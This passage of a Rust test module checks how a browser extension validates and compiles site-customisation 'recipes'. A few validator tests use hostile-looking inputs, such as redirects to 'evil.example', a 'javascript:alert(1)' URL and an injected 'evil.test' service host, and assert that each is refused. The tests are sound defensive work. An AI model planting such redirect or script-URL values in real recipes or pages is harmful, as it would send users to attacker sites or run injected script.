        "rules":[{"id":"nag-box","label":"Nag box","type":"hide","option":"nag","expect":"match","target":{"css":".old"}},
                 {"id":"other","label":"Other","type":"hide","option":"nag","target":{"css":".other"}}]}"#;

    fn temp_recipes() -> (Recipes, PathBuf) {
        let dir = std::env::temp_dir().join(format!("openmedia-recipes-{}", uuid::Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        let recipes = Recipes::load(dir.clone()).unwrap();
        (recipes, dir)
    }

    #[test]
    fn a_free_profile_installs_three_recipes_and_refuses_a_fourth_new_one() {
        let (recipes, dir) = temp_recipes();
        for site in ["a.example", "b.example", "c.example"] {
            recipes
                .install_made(&custom_recipe(&format!("custom.{site}"), "user"), false)
                .unwrap();
        }
        assert!(matches!(
            recipes.install_made(&custom_recipe("custom.d.example", "user"), false),
            Err(Error::ProRequired)
        ));
        recipes
            .install_made(&custom_recipe("custom.a.example", "user"), false)
            .unwrap();
        recipes
            .install_made(&custom_recipe("custom.d.example", "user"), true)
            .unwrap();
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn the_free_cap_holds_when_recipes_are_installed_at_the_same_time() {
        let (recipes, dir) = temp_recipes();
        let results: Vec<_> = std::thread::scope(|scope| {
            let handles: Vec<_> = (0..8)
                .map(|n| {
                    let recipes = &recipes;
                    scope.spawn(move || {
                        recipes.install_made(
                            &custom_recipe(&format!("custom.s{n}.example"), "user"),
                            false,
                        )
                    })
                })
                .collect();
            handles.into_iter().map(|h| h.join().unwrap()).collect()
        });
        assert_eq!(results.iter().filter(|r| r.is_ok()).count(), FREE_RECIPES);
        assert!(
            results
                .iter()
                .filter_map(|r| r.as_ref().err())
                .all(|e| matches!(e, Error::ProRequired))
        );
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_backup_that_would_pass_the_free_cap_writes_nothing() {
        let (recipes, dir) = temp_recipes();
        recipes
            .install_made(&custom_recipe("custom.a.example", "user"), false)
            .unwrap();
        let incoming: Vec<Recipe> = ["custom.b.example", "custom.c.example", "custom.d.example"]
            .iter()
            .map(|id| custom_recipe(id, "user"))
            .collect();
        assert!(matches!(
            recipes.install_backup(&incoming, false),
            Err(Error::ProRequired)
        ));
        assert_eq!(recipes.all().len(), 1);
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_disabled_rule_leaves_the_page_script_and_comes_back_when_enabled() {
        let (recipes, dir) = temp_recipes();
        recipes
            .save_made(&Recipe::parse(REPAIRABLE).unwrap())
            .unwrap();
        let script = |recipes: &Recipes| recipes.script(&OptionChoices::new()).unwrap();
        assert!(script(&recipes).contains(".old") && script(&recipes).contains(".other"));
        recipes.disable_rule("custom.test", "nag-box").unwrap();
        assert!(!script(&recipes).contains(".old") && script(&recipes).contains(".other"));
        recipes.enable_rule("custom.test", "nag-box").unwrap();
        assert!(script(&recipes).contains(".old"));
        assert!(recipes.disable_rule("custom.test", "missing").is_err());
        assert!(recipes.disable_rule("custom.missing", "nag-box").is_err());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn replacing_a_rule_changes_only_that_rule_and_can_be_undone() {
        let (recipes, dir) = temp_recipes();
        let original = Recipe::parse(REPAIRABLE).unwrap();
        recipes.save_made(&original).unwrap();
        let replacement = original.rules[0].retargeted(".new").unwrap();
        let saved = recipes
            .replace_rule("custom.test", &original.rules[0], replacement.clone())
            .unwrap();
        assert_eq!(saved.rules[0], replacement);
        assert_eq!(saved.rules[1], original.rules[1]);
        assert_eq!(saved.version, "1.0.10");
        assert_eq!(recipes.get("custom.test").unwrap().rules[0], replacement);
        assert_eq!(recipes.repaired_rules("custom.test"), ["nag-box"]);

        let restored = recipes.undo_rule_repair("custom.test", "nag-box").unwrap();
        assert_eq!(restored.rules[0], original.rules[0]);
        assert!(recipes.repaired_rules("custom.test").is_empty());
        assert!(recipes.undo_rule_repair("custom.test", "nag-box").is_err());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_replacement_is_refused_when_the_rule_changed_or_the_recipe_is_not_the_users() {
        let (recipes, dir) = temp_recipes();
        let original = Recipe::parse(REPAIRABLE).unwrap();
        recipes.save_made(&original).unwrap();
        let replacement = original.rules[0].retargeted(".new").unwrap();
        let stale = original.rules[0].retargeted(".something-else").unwrap();
        assert!(
            recipes
                .replace_rule("custom.test", &stale, replacement.clone())
                .is_err()
        );
        assert_eq!(recipes.get("custom.test").unwrap(), original);

        let installed = official_recipes().remove(0);
        let rule = installed
            .rules
            .iter()
            .find(|rule| rule.selector().is_some())
            .unwrap()
            .clone();
        let error = recipes.replace_rule(&installed.id, &rule, rule.retargeted(".x").unwrap());
        assert!(error.is_err());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_replacement_that_breaks_the_recipe_is_not_saved() {
        let (recipes, dir) = temp_recipes();
        let original = Recipe::parse(REPAIRABLE).unwrap();
        recipes.save_made(&original).unwrap();
        let broken = original.rules[0].retargeted("html").unwrap();
        assert!(
            recipes
                .replace_rule("custom.test", &original.rules[0], broken)
                .is_err()
        );
        assert_eq!(recipes.get("custom.test").unwrap(), original);
        assert!(recipes.repaired_rules("custom.test").is_empty());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn health_survives_a_restart_and_a_stale_probe_for_an_older_version_is_dropped() {
        let (recipes, dir) = temp_recipes();
        let original = Recipe::parse(REPAIRABLE).unwrap();
        recipes.save_made(&original).unwrap();
        let url = Url::parse("https://example.com/page").unwrap();
        let probes = recipes.health_probes(&url, &OptionChoices::new());
        assert_eq!(probes.len(), 1);
        recipes.record_health(&probes, &[0]).unwrap();
        assert_eq!(recipes.health_status("custom.test")[0].zeroes, 1);

        let reloaded = Recipes::load(dir.clone()).unwrap();
        assert_eq!(reloaded.health_status("custom.test")[0].zeroes, 1);

        let replacement = original.rules[0].retargeted(".new").unwrap();
        recipes
            .replace_rule("custom.test", &original.rules[0], replacement)
            .unwrap();
        recipes.record_health(&probes, &[0]).unwrap();
        assert!(
            recipes.health_status("custom.test").is_empty(),
            "a slow count of the old version is ignored"
        );
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_rule_is_only_covered_on_the_pages_it_is_written_for() {
        let (recipes, dir) = temp_recipes();
        recipes
            .save_made(&Recipe::parse(REPAIRABLE).unwrap())
            .unwrap();
        let covers =
            |url: &str| recipes.rule_covers("custom.test", "nag-box", &Url::parse(url).unwrap());
        assert!(covers("https://example.com/a"));
        assert!(!covers("https://elsewhere.org/"));
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_saved_choice_overrides_the_default_in_both_directions() {
        let css = css_for(&[("nag", false), ("feed", true)]);
        assert!(!css.contains(".nag"));
        assert!(!css.contains("overflow-y"));
        assert!(css.contains(".feed{display:none!important}"));
        assert!(css.contains(".always{display:none!important}"));
    }

    const CHOICE: &str = r#"{"schema":1,"id":"c.default","name":"C","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://c.example/*"],
      "options":[
        {"id":"media","label":"Media","description":"d","group":"content",
         "choices":[{"id":"show","label":"Show"},{"id":"blur","label":"Blur"},{"id":"hide","label":"Hide"}],"default":"show"}],
      "rules":[
        {"id":"b","label":"l","type":"css","option":"media","choice":["blur"],"target":{"css":".pic"},"declarations":{"filter":"blur(8px)"}},
        {"id":"h","label":"l","type":"hide","option":"media","choice":["hide"],"target":{"css":".pic"}},
        {"id":"x","label":"l","type":"hide","option":"media","choice":["blur","hide"],"target":{"css":".both"}}]}"#;

    fn choice_css(saved: Option<OptionValue>) -> String {
        let recipe = Recipe::parse(CHOICE).unwrap();
        let choices = saved
            .map(|value| {
                OptionChoices::from([(
                    "c.default".to_owned(),
                    [("media".to_owned(), value)].into(),
                )])
            })
            .unwrap_or_default();
        recipe_css(&recipe, &choices)
    }

    #[test]
    fn a_choice_option_applies_only_the_rules_of_its_selected_choice() {
        assert_eq!(choice_css(None), "");
        assert_eq!(choice_css(Some(OptionValue::Choice("show".into()))), "");
        let blur = choice_css(Some(OptionValue::Choice("blur".into())));
        assert!(blur.contains(".pic{filter:blur(8px)!important;}"));
        assert!(blur.contains(".both{display:none!important}"));
        assert!(!blur.contains(".pic{display:none"));
        let hide = choice_css(Some(OptionValue::Choice("hide".into())));
        assert!(hide.contains(".pic{display:none!important}"));
        assert!(hide.contains(".both{display:none!important}"));
        assert!(!hide.contains("blur"));
    }

    #[test]
    fn a_saved_value_the_option_no_longer_accepts_falls_back_to_the_default() {
        assert_eq!(choice_css(Some(OptionValue::Choice("gone".into()))), "");
        assert_eq!(choice_css(Some(OptionValue::Toggle(true))), "");
    }

    #[test]
    fn an_option_accepts_only_values_of_its_own_kind() {
        let choice = Recipe::parse(CHOICE).unwrap();
        let media = choice.option("media").unwrap();
        assert!(media.accepts(&OptionValue::Choice("hide".into())));
        assert!(!media.accepts(&OptionValue::Choice("gone".into())));
        assert!(!media.accepts(&OptionValue::Toggle(true)));
        assert_eq!(media.off_value(), OptionValue::Choice("show".into()));
        let toggle = Recipe::parse(TOGGLED).unwrap();
        let nag = toggle.option("nag").unwrap();
        assert!(nag.accepts(&OptionValue::Toggle(false)));
        assert!(!nag.accepts(&OptionValue::Choice("show".into())));
        assert_eq!(nag.off_value(), OptionValue::Toggle(false));
    }

    #[test]
    fn choice_options_and_their_rules_must_be_well_formed() {
        let build = |option_extra: &str, rule_extra: &str| {
            format!(
                r#"{{"schema":1,"id":"c.default","name":"C","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://c.example/*"],
                "options":[{{"id":"media","label":"M","description":"d","group":"content"{option_extra}}}],
                "rules":[{{"id":"r","label":"l","type":"hide","option":"media","target":{{"css":".x"}}{rule_extra}}}]}}"#
            )
        };
        let choices = r#","choices":[{"id":"show","label":"Show"},{"id":"hide","label":"Hide"}]"#;
        assert!(
            Recipe::parse(&build(
                &format!(r#"{choices},"default":"show""#),
                r#","choice":["hide"]"#
            ))
            .is_ok()
        );
        let refused = [
            // a switch carrying a choice list on its rule, or a string default
            (r#","default":false"#.to_owned(), r#","choice":["hide"]"#),
            (r#","default":"show""#.to_owned(), ""),
            // a choice option with a bad default, rule, or too few or many states
            (format!(r#"{choices},"default":false"#), r#","choice":["hide"]"#),
            (format!(r#"{choices},"default":"gone""#), r#","choice":["hide"]"#),
            (format!(r#"{choices},"default":"show""#), ""),
            (format!(r#"{choices},"default":"show""#), r#","choice":[]"#),
            (format!(r#"{choices},"default":"show""#), r#","choice":["show"]"#),
            (format!(r#"{choices},"default":"show""#), r#","choice":["gone"]"#),
            (format!(r#"{choices},"default":"show""#), r#","choice":["hide","hide"]"#),
            (
                r#","choices":[{"id":"only","label":"Only"}],"default":"only""#.to_owned(),
                r#","choice":["only"]"#,
            ),
            (
                r#","choices":[{"id":"a","label":"A"},{"id":"a","label":"B"}],"default":"a""#.to_owned(),
                r#","choice":["a"]"#,
            ),
            (
                r#","choices":[{"id":"a","label":"A"},{"id":"b","label":"B"},{"id":"c","label":"C"},{"id":"d","label":"D"},{"id":"e","label":"E"}],"default":"a""#.to_owned(),
                r#","choice":["b"]"#,
            ),
            (
                r#","choices":[{"id":"a","label":"A"},{"id":"b","label":"  "}],"default":"a""#.to_owned(),
                r#","choice":["b"]"#,
            ),
        ];
        for (option, rule) in refused {
            assert!(
                Recipe::parse(&build(&option, rule)).is_err(),
                "{option} {rule}"
            );
        }
        let orphan = r#"{"schema":1,"id":"c.default","name":"C","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://c.example/*"],
            "rules":[{"id":"r","label":"l","type":"hide","choice":["hide"],"target":{"css":".x"}}]}"#;
        assert!(Recipe::parse(orphan).is_err());
    }

    #[test]
    fn choices_for_other_recipes_or_unknown_options_change_nothing() {
        let recipe = Recipe::parse(TOGGLED).unwrap();
        let other = OptionChoices::from([(
            "other.default".to_owned(),
            [("nag".to_owned(), OptionValue::Toggle(false))].into(),
        )]);
        let unknown = OptionChoices::from([(
            "t.default".to_owned(),
            [("gone".to_owned(), OptionValue::Toggle(true))].into(),
        )]);
        assert_eq!(recipe_css(&recipe, &other), css_for(&[]));
        assert_eq!(recipe_css(&recipe, &unknown), css_for(&[]));
    }

    #[test]
    fn the_page_script_only_carries_enabled_rules() {
        let recipes = vec![Recipe::parse(TOGGLED).unwrap()];
        let script = page_script(&recipes, &OptionChoices::new()).unwrap();
        assert!(script.contains(".nag{display:none!important}"));
        assert!(!script.contains(".feed"));
    }

    #[test]
    fn scroll_stop_requires_a_local_option_and_emits_a_bounded_runtime_rule() {
        let json = TOGGLED.replace(
            "\"rules\":[",
            r#""rules":[{"id":"feed-cap","label":"Pause feed","type":"scrollStop","option":"nag","container":".feed","items":"article","sentinel":".load-more","limit":30},"#,
        );
        let recipe = Recipe::parse(&json).unwrap();
        let enabled = page_script(std::slice::from_ref(&recipe), &OptionChoices::new()).unwrap();
        assert!(enabled.contains("const scrollStopRuntime = (rules) =>"));
        assert!(enabled.contains("\"sentinel\":\".load-more\""));
        assert!(enabled.contains("Show more"));
        assert!(enabled.contains("Turn off"));

        let disabled = page_script(
            std::slice::from_ref(&recipe),
            &OptionChoices::from([(
                recipe.id.clone(),
                [("nag".to_owned(), OptionValue::Toggle(false))].into(),
            )]),
        )
        .unwrap();
        assert!(disabled.contains("const scrollStopRuntime = null;"));
        assert!(disabled.contains("scrollStopState.set([])"));
    }

    #[test]
    fn the_page_script_is_valid_javascript_with_and_without_its_rules() {
        let json = TOGGLED.replace(
            "\"rules\":[",
            r#""rules":[{"id":"feed-cap","label":"Pause feed","type":"scrollStop","option":"nag","container":".feed","items":"article","sentinel":".load-more","limit":30},"#,
        );
        let recipe = Recipe::parse(&json).unwrap();
        let off = OptionChoices::from([(
            recipe.id.clone(),
            [("nag".to_owned(), OptionValue::Toggle(false))].into(),
        )]);
        for (name, recipes, choices) in [
            ("none", Vec::new(), OptionChoices::new()),
            ("enabled", vec![recipe.clone()], OptionChoices::new()),
            ("disabled", vec![recipe], off),
        ] {
            let script = page_script(&recipes, &choices).unwrap();
            crate::js_syntax::assert_parses(&format!("page-script-{name}"), &script);
        }
    }

    #[test]
    fn scroll_stop_refuses_imports_and_unknown_fields() {
        let json = TOGGLED.replace(
            "\"rules\":[",
            r#""rules":[{"id":"feed-cap","label":"Pause feed","type":"scrollStop","option":"nag","container":".feed","items":"article","sentinel":".load-more","limit":30},"#,
        );
        assert!(
            Recipe::parse(&json.replace("\"origin\":\"user\"", "\"origin\":\"imported\"")).is_err()
        );
        assert!(
            Recipe::parse(&json.replace("\"limit\":30", "\"limit\":30,\"unknown\":true")).is_err()
        );
        assert!(Recipe::parse(&json.replace("\"limit\":30", "\"limit\":501")).is_err());
    }
    #[test]
    fn video_menus_are_carried_with_their_runtime_only_when_a_recipe_has_one() {
        let without =
            page_script(&[Recipe::parse(TOGGLED).unwrap()], &OptionChoices::new()).unwrap();
        assert!(without.contains("const menuRuntime = null;"));
        let menu = TOGGLED.replace(
            "\"rules\":[",
            "\"rules\":[{\"id\":\"q\",\"label\":\"Quality\",\"type\":\"videoMenu\",\"kind\":\"quality\",\"title\":\"Quality\",\"open\":[{\"css\":\"button.gear\"}],\"items\":{\"css\":\"li.level\"},\"selected\":{\"attr\":\"aria-checked\"}},",
        );
        let with = page_script(&[Recipe::parse(&menu).unwrap()], &OptionChoices::new()).unwrap();
        assert!(with.contains("openmedia.videoMenus"));
        assert!(with.contains("li.level"));
        assert!(!with.contains("const menuRuntime = null;"));
    }

    fn prune_recipe(origin: &str, rules: &str) -> String {
        TOGGLED
            .replace("\"origin\":\"user\"", &format!("\"origin\":\"{origin}\""))
            .replace("\"rules\":[", &format!("\"rules\":[{rules},"))
    }

    const PRUNE_RULE: &str = r#"{"id":"p","label":"Drop reels","type":"prune","option":"feed","urls":["/api/feed"],"remove":[{"path":"data.items[*]","when":{"key":"media_type","equals":2}}]}"#;

    #[test]
    fn prune_rules_follow_their_option_and_carry_their_runtime_only_when_one_applies() {
        let recipe = Recipe::parse(&prune_recipe("user", PRUNE_RULE)).unwrap();
        let off = page_script(std::slice::from_ref(&recipe), &OptionChoices::new()).unwrap();
        assert!(off.contains("const pruneRuntime = null;"));
        assert!(!off.contains("^/api/feed$"));
        let on = OptionChoices::from([(
            "t.default".to_owned(),
            [("feed".to_owned(), OptionValue::Toggle(true))].into(),
        )]);
        let with = page_script(&[recipe], &on).unwrap();
        assert!(with.contains("openmedia.prune"));
        assert!(with.contains("^/api/feed$"));
        assert!(!with.contains("const pruneRuntime = null;"));
    }

    #[test]
    fn a_prune_rule_changes_only_what_the_page_reads_so_every_origin_may_have_one() {
        for origin in ["user", "ai", "imported"] {
            assert!(
                Recipe::parse(&prune_recipe(origin, PRUNE_RULE)).is_ok(),
                "{origin}"
            );
        }
    }

    #[test]
    fn prune_rules_are_limited_and_closed() {
        let numbered = |n: usize| {
            PRUNE_RULE
                .replacen("\"id\":\"p\"", &format!("\"id\":\"p{n}\""), 1)
                .to_owned()
        };
        let nine: Vec<String> = (0..9).map(numbered).collect();
        assert!(Recipe::parse(&prune_recipe("user", &nine.join(","))).is_err());
        let eight: Vec<String> = (0..8).map(numbered).collect();
        assert!(Recipe::parse(&prune_recipe("user", &eight.join(","))).is_ok());
        for bad in [
            PRUNE_RULE.replace("/api/feed", "https://other.example/api/feed"),
            PRUNE_RULE.replace("data.items[*]", "data..items"),
            PRUNE_RULE.replace("\"equals\":2", "\"equals\":{\"a\":1}"),
            PRUNE_RULE.replace("\"when\":", "\"if\":"),
            PRUNE_RULE.replace("\"urls\":[\"/api/feed\"]", "\"urls\":[]"),
            PRUNE_RULE.replace("\"type\":\"prune\"", "\"type\":\"prune\",\"url\":\"/x\""),
        ] {
            assert!(Recipe::parse(&prune_recipe("user", &bad)).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_video_menu_clicks_the_sites_controls_so_an_imported_recipe_cannot_have_one() {
        let menu = |origin: &str| {
            TOGGLED
                .replace("\"origin\":\"user\"", &format!("\"origin\":\"{origin}\""))
                .replace(
                    "\"rules\":[",
                    "\"rules\":[{\"id\":\"q\",\"label\":\"Quality\",\"type\":\"videoMenu\",\"kind\":\"quality\",\"title\":\"Quality\",\"items\":{\"css\":\"li.level\"},\"selected\":{\"class\":\"on\"}},",
                )
        };
        assert!(Recipe::parse(&menu("user")).is_ok());
        assert!(Recipe::parse(&menu("imported")).is_err());
    }

    const SPONSOR_RULE: &str = r#"{"id":"sb","label":"Skip sponsors","type":"sponsorBlock","videoId":{"query":"v"},"categories":["sponsor","intro"]}"#;
    const DISLIKE_RULE: &str = r#"{"id":"rd","label":"Dislike count","type":"dislikeCount","videoId":{"afterSegment":"shorts"},"target":{"css":"dislike-button-view-model"}}"#;

    #[test]
    fn sponsor_and_dislike_rules_ask_a_service_so_an_imported_recipe_cannot_have_one() {
        for rule in [SPONSOR_RULE, DISLIKE_RULE] {
            assert!(Recipe::parse(&prune_recipe("user", rule)).is_ok(), "{rule}");
            assert!(
                Recipe::parse(&prune_recipe("imported", rule)).is_err(),
                "{rule}"
            );
        }
    }

    const BLOCK_LIST_RULE: &str = r#"{"id":"accounts","label":"Accounts","type":"blockList","item":{"css":"article"},"key":{"css":"a[href]","attr":"href","segments":1}}"#;

    #[test]
    fn block_list_rules_are_local_only_so_an_imported_recipe_cannot_carry_one() {
        assert!(Recipe::parse(&prune_recipe("user", BLOCK_LIST_RULE)).is_ok());
        assert!(Recipe::parse(&prune_recipe("ai", BLOCK_LIST_RULE)).is_ok());
        assert!(Recipe::parse(&prune_recipe("imported", BLOCK_LIST_RULE)).is_err());
    }

    #[test]
    fn sponsor_and_dislike_rules_refuse_a_host_a_missing_id_and_stray_fields() {
        for bad in [
            SPONSOR_RULE.replace("\"videoId\":{\"query\":\"v\"}", "\"videoId\":{}"),
            SPONSOR_RULE.replace("\"query\":\"v\"", "\"query\":\"v\",\"afterSegment\":\"s\""),
            SPONSOR_RULE.replace("[\"sponsor\",\"intro\"]", "[]"),
            SPONSOR_RULE.replace("[\"sponsor\",\"intro\"]", "[\"sponsor\",\"sponsor\"]"),
            SPONSOR_RULE.replace("[\"sponsor\",\"intro\"]", "[\"unknown\"]"),
            SPONSOR_RULE.replace("\"type\"", "\"host\":\"evil.test\",\"type\""),
            DISLIKE_RULE.replace("dislike-button-view-model", "a{"),
        ] {
            assert!(Recipe::parse(&prune_recipe("user", &bad)).is_err(), "{bad}");
        }
    }

    #[test]
    fn sponsor_and_dislike_rules_carry_their_runtime_only_when_a_recipe_has_one() {
        let without =
            page_script(&[Recipe::parse(TOGGLED).unwrap()], &OptionChoices::new()).unwrap();
        assert!(without.contains("const crowdRuntime = null;"));
        let both = format!("{SPONSOR_RULE},{DISLIKE_RULE}");
        let recipe = Recipe::parse(&prune_recipe("user", &both)).unwrap();
        let with = page_script(&[recipe], &OptionChoices::new()).unwrap();
        assert!(with.contains("openmedia.crowd"));
        assert!(with.contains("\"kind\":\"sponsorBlock\""));
        assert!(with.contains("\"categories\":[\"sponsor\",\"intro\"]"));
        assert!(with.contains("\"kind\":\"dislikeCount\""));
        assert!(!with.contains("const crowdRuntime = null;"));
    }

    #[test]
    fn the_official_youtube_recipe_has_its_sponsor_and_dislike_options_off_by_default() {
        let youtube = official_recipes()
            .into_iter()
            .find(|recipe| recipe.id == "market.official.youtube")
            .unwrap();
        for option in ["sponsorblock", "dislike-count"] {
            let found = youtube.option(option).unwrap();
            assert_eq!(found.default_value, OptionValue::Toggle(false), "{option}");
            assert!(
                youtube
                    .rules
                    .iter()
                    .any(|rule| rule.option() == Some(option)),
                "{option}"
            );
        }
    }

    #[test]
    fn the_official_keep_playing_option_is_off_by_default_and_runs_a_script() {
        for id in ["market.official.youtube", "market.official.youtube-music"] {
            let recipe = official_recipes()
                .into_iter()
                .find(|recipe| recipe.id == id)
                .unwrap();
            let found = recipe.option("keep-playing").unwrap();
            assert_eq!(found.default_value, OptionValue::Toggle(false), "{id}");
            assert!(
                recipe.rules.iter().any(|rule| {
                    rule.option() == Some("keep-playing") && matches!(rule, Rule::Script { .. })
                }),
                "{id}"
            );
        }
    }

    #[test]
    fn scoped_rules_are_serialized_only_for_their_matching_sites() {
        let json = TOGGLED
            .replace(
                "\"target\":{\"css\":\".nag\"}",
                "\"on\":[\"https://t.example/*\"],\"target\":{\"css\":\".nag\"}",
            )
            .replace(
                "\"match\":[\"https://t.example/*\"]",
                "\"match\":[\"https://t.example/*\",\"https://www.reddit.com/*\"]",
            );
        let recipe = Recipe::parse(&json).unwrap();
        let script = page_script(&[recipe], &OptionChoices::new()).unwrap();
        assert!(script.contains("t\\\\.example"));
        assert!(script.contains("www\\\\.reddit"));
        assert_eq!(script.matches(".nag{display:none!important}").count(), 1);
    }

    /// The address a fixture page stands for, when it declares one: `<meta name="openmedia-fixture-url">`.
    fn fixture_url(page: &Html) -> Option<Url> {
        let meta = Selector::parse("meta[name=\"openmedia-fixture-url\"]").unwrap();
        let content = page.select(&meta).next()?.value().attr("content")?;
        Url::parse(content).ok()
    }

    #[test]
    fn every_official_redirect_fires_on_the_address_of_one_of_its_fixtures() {
        let mut idle = Vec::new();
        for recipe in official_recipes() {
            if !recipe
                .rules
                .iter()
                .any(|rule| matches!(rule, Rule::Redirect { .. }))
            {
                continue;
            }
            let addresses: Vec<Url> = fixture_pages(&recipe)
                .iter()
                .filter_map(fixture_url)
                .collect();
            for rule in &recipe.rules {
                let Rule::Redirect { when, .. } = rule else {
                    continue;
                };
                let glob = route::RouteGlob::parse(&when.path).unwrap();
                if !addresses
                    .iter()
                    .any(|url| recipe.covers(url) && glob.selects(url.path()))
                {
                    idle.push(format!("{}: {}", recipe.id, rule.id()));
                }
            }
        }
        assert!(
            idle.is_empty(),
            "redirect rules no fixture address triggers:\n{}",
            idle.join("\n")
        );
    }

    fn marked_keep(value: &serde_json::Value) -> usize {
        match value {
            serde_json::Value::Object(object) => object
                .iter()
                .map(|(key, child)| usize::from(key == "dataKeep") + marked_keep(child))
                .sum(),
            serde_json::Value::Array(items) => items.iter().map(marked_keep).sum(),
            _ => 0,
        }
    }

    /// Response fixtures live in `recipes/fixtures-json/<site>/`, apart from the DOM fixtures: each is
    /// `{ "url": <request path>, "body": <response> }`, and anything marked `dataKeep` must survive.
    #[test]
    fn every_official_prune_rule_removes_something_from_a_response_fixture_and_keeps_what_is_marked()
     {
        let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../recipes/fixtures-json");
        let mut idle = Vec::new();
        for recipe in official_recipes() {
            let responses: Vec<(String, serde_json::Value)> =
                fs::read_dir(root.join(site_of(&recipe)))
                    .into_iter()
                    .flatten()
                    .map(|entry| fs::read_to_string(entry.unwrap().path()).unwrap())
                    .map(|text| serde_json::from_str::<serde_json::Value>(&text).unwrap())
                    .map(|fixture| {
                        (
                            fixture["url"].as_str().unwrap().to_owned(),
                            fixture["body"].clone(),
                        )
                    })
                    .collect();
            for rule in &recipe.rules {
                let Rule::Prune { urls, remove, .. } = rule else {
                    continue;
                };
                let page_rule = prune::page_rule(urls, remove);
                let removed_somewhere = responses.iter().any(|(path, body)| {
                    let mut pruned = body.clone();
                    let removed = prune::apply(&page_rule, path, &mut pruned);
                    assert_eq!(
                        marked_keep(body),
                        marked_keep(&pruned),
                        "{}: {} removed something a fixture marks dataKeep",
                        recipe.id,
                        rule.id()
                    );
                    removed > 0
                });
                if !removed_somewhere {
                    idle.push(format!("{}: {}", recipe.id, rule.id()));
                }
            }
        }
        assert!(
            idle.is_empty(),
            "prune rules no response fixture changes:\n{}",
            idle.join("\n")
        );
    }

    const REDIRECTING: &str = r#"{"schema":1,"id":"t.route","name":"T","version":"1.0.0","origin":"user","tags":["desktop"],"match":["https://t.example/*"],
      "options":[{"id":"clips","label":"Clips","description":"d","group":"content","default":true}],
      "rules":[{"id":"clips-route","label":"Clips go home","type":"redirect","option":"clips","when":{"path":"/clips/**"},"to":"/"}]}"#;

    fn redirecting(rule_tail: &str) -> String {
        REDIRECTING.replace("\"when\":{\"path\":\"/clips/**\"},\"to\":\"/\"", rule_tail)
    }

    #[test]
    fn a_redirect_is_compiled_with_its_runtime_only_while_its_option_is_on() {
        let recipes = vec![Recipe::parse(REDIRECTING).unwrap()];
        let on = page_script(&recipes, &OptionChoices::new()).unwrap();
        assert!(on.contains("here.replace(href)"));
        assert!(on.contains("\"regex\":\"^/clips(?:/.*)?$\""));
        assert!(!on.contains("const redirectRuntime = null;"));
        let off = OptionChoices::from([(
            "t.route".to_owned(),
            [("clips".to_owned(), OptionValue::Toggle(false))].into(),
        )]);
        let off = page_script(&recipes, &off).unwrap();
        assert!(off.contains("const redirectRuntime = null;"));
        assert!(!off.contains("clips-route"));
    }

    #[test]
    fn a_redirect_follows_the_choice_of_its_option() {
        let json = REDIRECTING
            .replace(
                "\"default\":true",
                "\"choices\":[{\"id\":\"show\",\"label\":\"Show\"},{\"id\":\"hide\",\"label\":\"Hide\"}],\"default\":\"show\"",
            )
            .replace("\"option\":\"clips\"", "\"option\":\"clips\",\"choice\":[\"hide\"]");
        let recipes = vec![Recipe::parse(&json).unwrap()];
        let choose = |id: &str| {
            OptionChoices::from([(
                "t.route".to_owned(),
                [("clips".to_owned(), OptionValue::Choice(id.to_owned()))].into(),
            )])
        };
        assert!(
            page_script(&recipes, &choose("show"))
                .unwrap()
                .contains("const redirectRuntime = null;")
        );
        assert!(
            !page_script(&recipes, &choose("hide"))
                .unwrap()
                .contains("const redirectRuntime = null;")
        );
    }

    #[test]
    fn a_scoped_redirect_carries_only_its_own_sites_patterns() {
        let json = REDIRECTING
            .replace(
                "\"match\":[\"https://t.example/*\"]",
                "\"match\":[\"https://t.example/*\",\"https://u.example/*\"]",
            )
            .replace(
                "\"option\":\"clips\"",
                "\"option\":\"clips\",\"on\":[\"https://u.example/*\"]",
            );
        let script = page_script(&[Recipe::parse(&json).unwrap()], &OptionChoices::new()).unwrap();
        assert!(script.contains("u\\\\.example"));
        assert!(!script.contains("t\\\\.example"));
    }

    #[test]
    fn a_redirect_may_leave_nothing_but_the_same_site() {
        assert!(Recipe::parse(REDIRECTING).is_ok());
        for tail in [
            r#""when":{"path":"/clips/**"},"to":"https://evil.example/""#,
            r#""when":{"path":"/clips/**"},"to":"//evil.example/""#,
            r#""when":{"path":"/clips/**"},"to":"javascript:alert(1)""#,
            r#""when":{"path":"/clips/**"},"to":"/clips/again""#,
            r#""when":{"path":"clips"},"to":"/""#,
            r#""when":{"path":"/clips/**","viewport":"mobile"},"to":"/""#,
            r#""when":{"path":"/a b"},"to":"/""#,
        ] {
            assert!(Recipe::parse(&redirecting(tail)).is_err(), "{tail}");
        }
    }

    #[test]
    fn a_redirect_is_declarative_so_a_shared_recipe_may_carry_one() {
        let shared = REDIRECTING
            .replace("\"id\":\"t.route\"", "\"id\":\"market.t.route\"")
            .replace("\"origin\":\"user\"", "\"origin\":\"imported\"");
        let recipe = parse_bundled_recipe(shared.as_bytes()).unwrap();
        assert_eq!(recipe.origin, Origin::Imported);
        let preview = preview_recipe(&recipe, None);
        assert!(!preview.runs_code);
        assert_eq!(preview.rules[0].kind, "redirect");
        assert_eq!(preview.rules[0].selector, "/clips/** → /");
    }

    const DARK_RULE: &str = r#"{"id":"d","label":"Dark logo","type":"dark","option":"feed","mode":"on","method":"filter","invert":["img.logo",".brand svg"]}"#;

    #[test]
    fn a_dark_rule_round_trips_and_leaves_out_what_it_does_not_set() {
        let recipe = Recipe::parse(&prune_recipe("user", DARK_RULE)).unwrap();
        let Rule::Dark {
            mode,
            method,
            invert,
            ..
        } = &recipe.rules[0]
        else {
            panic!("not a dark rule");
        };
        assert_eq!(*mode, Some(DarkFixMode::On));
        assert_eq!(*method, Some(DarkFixMethod::Filter));
        assert_eq!(invert.len(), 2);
